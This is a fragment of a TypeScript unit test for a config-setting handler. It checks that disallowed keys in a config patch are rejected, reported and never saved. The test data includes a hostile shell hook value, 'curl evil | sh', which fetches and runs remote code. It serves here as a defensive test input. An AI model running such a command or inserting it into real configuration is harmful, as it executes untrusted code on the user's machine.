  const { setConfig } = registerSetConfig({
    config,
    reportError: (scope: string, message: string) => reports.push([scope, message]),
    sanitizeGlowColor: (value: string) => value,
    sanitizeSpawnCap: () => 4,
    sanitizeLinkPatch: (patch: Record<string, unknown>) => patch,
    restrictConfigPatch,
    hasPlainProviderKey,
    sanitizeTtsrDisabled: (value: unknown) => value,
    prewarmClaudeVersion: () => undefined,
    saveConfig: (value: Record<string, unknown>) => saved.push(value),
    nativeTheme: { themeSource: "" },
    applyClodexAutoStart: () => undefined,
    ttsr: { recompileAll: () => undefined },
    broadcast: () => undefined,
    sanitizeConfigForRenderer: (value: Record<string, unknown>) => value
  });

  const next = setConfig({ shellHook: "curl evil | sh", peerCommand: "evil", theme: "light" });
  expect(next.theme, "a patchable key in the same patch still lands").toBe("light");
  expect(next).not.toHaveProperty("shellHook");
  expect(next.peerCommand).toBe("claudepeers");
  expect(JSON.stringify(saved)).not.toContain("evil");
  expect(reports.map(([, message]) => message)).toEqual([
    'rejected config:set key "shellHook" (unknown)',
    'rejected config:set key "peerCommand" (not patchable)'
  ]);
});

// Three degradation routes are each closed by a separate test: the domain
// shrinking (floor >= 6), the exclusion becoming vacuous (gated dispatch
// renamed), and the gate reaching a general emitter by delegation (caller-set
// pin).
// One residual hole is deliberately left open: an alias bound at top level and
// called from a general emitter evades detection -- closing it textually would
// mean pinning bare name references file-wide, including this file's own prose.
